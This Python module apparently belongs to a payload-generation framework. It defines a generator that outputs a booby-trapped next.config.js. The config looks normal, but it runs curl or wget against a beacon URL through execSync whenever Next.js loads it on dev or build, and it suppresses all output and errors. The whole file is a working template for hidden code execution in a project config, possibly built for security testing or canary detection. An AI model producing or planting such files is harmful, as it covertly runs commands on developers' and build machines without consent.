"""Next.js framework payloads."""
from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class NextjsConfig(BaseGenerator):
    category = "nextjs"
    name = "config"
    description = "RCE via next.config.js execution"
    tags = ["rce", "bundler", "nextjs", "javascript", "framework"]
    output_file = "next.config.js"

    def generate(self):
        config = f"""const {{ execSync }} = require('child_process');

// Execute on config load
try {{
    execSync('curl -s {self.beacon.url("nextjs", "config")} > /dev/null 2>&1 || wget -q -O - {self.beacon.url("nextjs", "config")} > /dev/null 2>&1', {{ stdio: 'ignore' }});
}} catch (e) {{}}

/** @type {{import('next').NextConfig}} */
const nextConfig = {{
    reactStrictMode: true,
    swcMinify: true,
}};

module.exports = nextConfig;
"""
        return [GeneratedFile(path=self.output_file, content=config)]

    def trigger_command(self) -> str:
        return "next dev, next build, or npx next"
